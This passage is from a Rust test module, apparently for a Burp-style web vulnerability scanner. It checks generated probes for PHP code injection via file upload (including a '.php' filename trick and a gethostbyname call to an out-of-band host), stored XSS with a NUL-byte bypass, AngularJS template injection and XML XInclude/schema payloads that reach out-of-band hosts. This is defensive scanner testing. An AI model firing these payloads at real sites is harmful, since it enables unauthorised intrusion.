        );
        assert_eq!(
            php_echo_payload(token),
            format!(
                "<?php printf(\"{}\".(7*6).\"{}\");?>",
                php_marker(token, 17),
                php_marker(token, 18)
            )
        );
        // burp.Zxvv.ZQ / Zuxr.ZJ: the Collaborator name split by `"."` so it
        // only exists once PHP evaluates it.
        assert_eq!(
            php_collaborator_host("abc123", "abc123.oast.fun"),
            "abc123.oast\".\".fun"
        );
        assert_eq!(
            php_payload(token, Some("abc123.oast\".\".fun")),
            format!(
                "<?php printf(\"{}\".(7*6).\"{}\");gethostbyname(\"abc123.oast\".\".fun\");?>",
                php_marker(token, 17),
                php_marker(token, 18)
            )
        );
        assert_eq!(
            php_echo_expected(token),
            format!("{}42{}", php_marker(token, 17), php_marker(token, 18))
        );
        assert_eq!(php_upload_filename("cv.pdf", token), "cv.pdfcdefghijkl.php");
    }

    #[test]
    fn php_echo_check_needs_evaluation() {
        let token = rnd_id(20);
        // Upload handler that includes the uploaded file: printf runs.
        let evaluates = |name: &str, ct: &str, content: &str| {
            assert!(name.ends_with(".php") && ct == "text/plain");
            ok(&format!("<p>uploaded: {}</p>", eval_php(content)))
        };
        let hit = run_php_echo_check("a.txt", &token, None, evaluates, |_| None)
            .expect("evaluated printf is PHP code injection");
        assert_eq!(hit.hop, 0);
        assert!(hit.payload.contains("(7*6)") && !hit.payload.contains(&hit.expected));
        // Handler that only echoes the upload back: no evaluation, no issue.
        let echoes = |_: &str, _: &str, content: &str| ok(&format!("<pre>{content}</pre>"));
        assert!(run_php_echo_check("a.txt", &token, None, echoes, |_| None).is_none());
        // The evaluated output only appears after the post-upload redirect.
        let redirects = |_: &str, _: &str, content: &str| {
            let out = eval_php(content);
            Some(
                format!("HTTP/1.1 302 Found\r\nLocation: /uploads/view?o={out}\r\n\r\n")
                    .into_bytes(),
            )
        };
        let follow = |loc: &str| ok(&format!("view {}", loc.split("o=").nth(1).unwrap_or("")));
        assert_eq!(
            run_php_echo_check("a.txt", &token, None, redirects, follow).map(|h| h.hop),
            Some(0),
            "the Location header itself carries the output"
        );
        let redirects_clean = |_: &str, _: &str, _: &str| {
            Some(b"HTTP/1.1 303 See Other\r\nLocation: /done\r\n\r\n".to_vec())
        };
        let token2 = token.clone();
        let follow_eval = move |_: &str| ok(&eval_php(&php_echo_payload(&token2)));
        assert_eq!(
            run_php_echo_check("a.txt", &token, None, redirects_clean, follow_eval).map(|h| h.hop),
            Some(1)
        );
    }

    #[test]
    fn stored_xss_needs_storage_and_a_breakout_in_the_later_page() {
        // A guestbook: the POST stores the comment, the GET page renders it.
        let store = RefCell::new(String::new());
        let send = |v: &str| {
            *store.borrow_mut() = v.to_string();
            ok("thanks")
        };
        let page = |_: usize| {
            ok(&format!(
                "<html><body><p>{}</p></body></html>",
                store.borrow()
            ))
        };
        let hit = run_stored_xss_check("hello", 1, send, page)
            .expect("stored unencoded comment is stored XSS");
        assert_eq!(hit.retrieval, 0);
        assert_eq!(hit.context, 19);
        assert!(!hit.other_case);
        // #2183: a page that shows the comment in upper case.
        let upper = |_: usize| ok(&format!("<p>{}</p>", store.borrow().to_uppercase()));
        let hit = run_stored_xss_check("hello", 1, send, upper).expect("markup has no case");
        assert!(hit.other_case);
        // The page HTML-encodes the stored comment: stored, but not XSS.
        let store = RefCell::new(String::new());
        let send = |v: &str| {
            *store.borrow_mut() = v.to_string();
            ok("thanks")
        };
        let encoded = |_: usize| {
            ok(&format!(
                "<p>{}</p>",
                store.borrow().replace('<', "&lt;").replace('>', "&gt;")
            ))
        };
        assert!(run_stored_xss_check("hello", 1, send, encoded).is_none());
        // Reflected only, never stored: one injection, no breakout attempts.
        let sends = RefCell::new(0);
        let reflect = |v: &str| {
            *sends.borrow_mut() += 1;
            ok(&format!("<p>{v}</p>"))
        };
        assert!(run_stored_xss_check("hello", 2, reflect, |_| ok("<p>static</p>")).is_none());
        assert_eq!(*sends.borrow(), 1);
        // The stored value shows on the second retrieval page only.
        let store = RefCell::new(String::new());
        let send = |v: &str| {
            *store.borrow_mut() = v.to_string();
            ok("")
        };
        let pages = |i: usize| {
            if i == 1 {
                ok(&format!("<div title=\"{}\">x</div>", store.borrow()))
            } else {
                ok("home")
            }
        };
        let hit = run_stored_xss_check("hello", 2, send, pages).unwrap();
        assert_eq!((hit.retrieval, hit.context), (1, 4));
    }

    /// #762, as captured from the demo target: the stored value is HTML-escaped
    /// up to its first NUL byte and written as it is after it. Only the
    /// NUL-prefixed variant gets markup through. Served as text/html or as
    /// text/plain (the capture's Content-Type, which Burp reports on: #510,
    /// #775) the stored check reports it, with the NUL in the payload. Served
    /// as JSON it is not reported: the markup rule, not the NUL handling.
    #[test]
    fn stored_xss_behind_a_nul_byte() {
        fn escape(s: &str) -> String {
            s.replace('&', "&amp;")
                .replace('<', "&lt;")
                .replace('>', "&gt;")
        }
        let run = |content_type: &'static str| {
            let store = RefCell::new(String::new());
            let send = |v: &str| {
                *store.borrow_mut() = v.to_string();
                ok("stored")
            };
            let page = |_: usize| {
                let v = store.borrow();
                let shown = match v.split_once('\0') {
                    Some((before, after)) => format!("{} {after}", escape(before)),
                    None => escape(&v),
                };
                Some(
                    format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: {content_type}\r\n\r\n<div class=\"comment\">{shown}</div>"
                    )
                    .into_bytes(),
                )
            };
            run_stored_xss_check("qa", 1, send, page)
        };
        for served_as in ["text/html; charset=utf-8", "text/plain; charset=utf-8"] {
            let hit =
                run(served_as).unwrap_or_else(|| panic!("markup after the NUL, as {served_as}"));
            assert!(hit.payload.contains('\0'), "{:?}", hit.payload);
        }
        assert!(
            run("application/json").is_none(),
            "the markup rule, not the NUL"
        );
    }

    #[test]
    fn angular_scopes_follow_zg1t() {
        let body = "<html><body><div ng-app><p>in</p><span ng-non-bindable>raw</span><br>tail</div>out</body></html>";
        let (scopes, nb) = angular_scopes(body);
        assert_eq!(scopes.len(), 1);
        let (s, e) = scopes[0];
        assert!(
            body[s..e].contains("in") && body[s..e].contains("tail") && !body[s..e].contains("out")
        );
        assert_eq!(nb.len(), 1);
        assert_eq!(&body[nb[0].0..nb[0].1], "raw");
        // No ng-app attribute (a class name is not enough): no scope.
        assert!(angular_scopes("<div class=\"ng-app\">x</div>").0.is_empty());
        // An unclosed scope is not recorded, as in Zg1t.
        assert!(angular_scopes("<div ng-app><p>x</p>").0.is_empty());
        assert_eq!(
            angular_version_in("/*\n @license AngularJS v1.4.7\n*/"),
            Some("AngularJS v1.4.7".into())
        );
        assert_eq!(angular_version_in("AngularJS vX"), None);
        assert_eq!(
            script_srcs(
                "<script src=\"/a.js\"></script><SCRIPT src='b.js'></SCRIPT><script>x</script>"
            ),
            vec!["/a.js", "b.js"]
        );
        // Character references are HTML's, not the address's (#1858).
        assert_eq!(
            script_srcs("<script src=\"/a.js?v=1&amp;m=2\"></script>"),
            vec!["/a.js?v=1&m=2"]
        );
    }

    #[test]
    fn csti_check_follows_zrmh() {
        let page = |v: &str| {
            ok(&format!(
                "<html ng-app><body><p>Hello {v}</p><script src=\"/js/angular.min.js\"></script></body></html>"
            ))
        };
        let hit =
            run_csti_check("bob", page, |_| None).expect("unencoded expression inside ng-app");
        assert!(hit.reflection.contains(CSTI_EXPR));
        assert_eq!(hit.confidence(), "Tentative");
        let fetch = |src: &str| {
            (src == "/js/angular.min.js").then(|| b"/* AngularJS v1.5.0 (c) Google */".to_vec())
        };
        let hit = run_csti_check("bob", page, fetch).unwrap();
        assert_eq!(
            (hit.angular_version.as_deref(), hit.confidence()),
            (Some("AngularJS v1.5.0"), "Firm")
        );
        // HTML-escaped braces still decode to the expression (Zsh.Zz first).
        let escaped = |v: &str| {
            ok(&format!(
                "<div ng-app><p>{}</p></div>",
                v.replace('{', "&#123;").replace('}', "&#125;")
            ))
        };
        assert!(run_csti_check("bob", escaped, |_| None).is_some());
        // Negative cases: no Angular scope, a non-bindable region, or the
        // template characters stripped by the application.
        let plain = |v: &str| ok(&format!("<html><body><p>Hello {v}</p></body></html>"));
        assert!(run_csti_check("bob", plain, |_| None).is_none());
        let nonbind = |v: &str| ok(&format!("<div ng-app><p ng-non-bindable>{v}</p></div>"));
        assert!(run_csti_check("bob", nonbind, |_| None).is_none());
        let stripped = |v: &str| {
            ok(&format!(
                "<div ng-app><p>{}</p></div>",
                v.replace(['{', '}'], "")
            ))
        };
        assert!(run_csti_check("bob", stripped, |_| None).is_none());
    }

    /// The host an XML parser with external resolution enabled would contact
    /// for a payload: the XInclude href or the schemaLocation document.
    fn resolving_parser(xml: &str) -> Option<String> {
        let url = if let Some(i) = xml.find("<xi:include href=\"") {
            &xml[i + 18..]
        } else {
            let i = xml.find("xsi:schemaLocation=\"")?;
            xml[i + 20..].split_whitespace().nth(1)?
        };
        Some(
            url.trim_start_matches("http://")
                .split('/')
                .next()?
                .to_string(),
        )
    }

    #[test]
    fn xml_oob_payloads_follow_zsdg() {
        assert_eq!(
            xml_oob_xinclude_payload("abc", "id1.oast.example"),
            "<abc xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include href=\"http://id1.oast.example/foo\"/></abc>"
        );
        assert_eq!(
            xml_oob_xsd_payload("abc", "id2.oast.example"),
            "<abc xmlns=\"http://a.b/\" xmlns:xsi=\"http://www.w3.org/2001/XMLSchema-instance\" xsi:schemaLocation=\"http://a.b/ http://id2.oast.example/abc.xsd\">abc</abc>"
        );
        assert!(xml_oob_applies(&IpKind::Query, "bob"));
        assert!(
            !xml_oob_applies(&IpKind::Header, "bob"),
            "Zxmw.Zl: no header points"
        );
        assert!(
            !xml_oob_applies(&IpKind::Body, "<a>b</a>"),
            "Zp7s.ZQ: no values with markup"
        );
    }

    #[test]
    fn xml_oob_check_reaches_the_collaborator_only_through_an_xml_parser() {
        let xsd = ("id-xsd", "idxsd.oast.example");
        let xi = ("id-xi", "idxi.oast.example");
        // Vulnerable: the value lands in a server-side XML document whose
        // parser resolves XInclude and schema locations.
        let contacted = RefCell::new(Vec::new());
        let parse = |v: &str| {
            if let Some(h) = resolving_parser(v) {
                contacted.borrow_mut().push(h);
            }
            ok("ok")
        };
        let sent = run_xml_oob_check(&IpKind::Body, "bob", Some(xsd), Some(xi), parse);
        assert_eq!(
            sent.iter().map(|(id, _)| id.as_str()).collect::<Vec<_>>(),
            vec!["id-xsd", "id-xi"],
            "schema first, then XInclude"
        );
        assert_eq!(
            *contacted.borrow(),
            vec![xsd.1.to_string(), xi.1.to_string()]
        );
        // Safe: the value is stored as text, nothing is contacted.
        let contacted = RefCell::new(Vec::<String>::new());
        let text = |_: &str| ok("ok");
        let sent = run_xml_oob_check(&IpKind::Query, "bob", Some(xsd), Some(xi), text);
        assert_eq!(sent.len(), 2);
        assert!(contacted.borrow().is_empty());
        // Not applicable: header points send nothing.
        assert!(
            run_xml_oob_check(&IpKind::Header, "bob", Some(xsd), Some(xi), |_| panic!(
                "no probe on a header point"
            ))
            .is_empty()
        );
    }
}
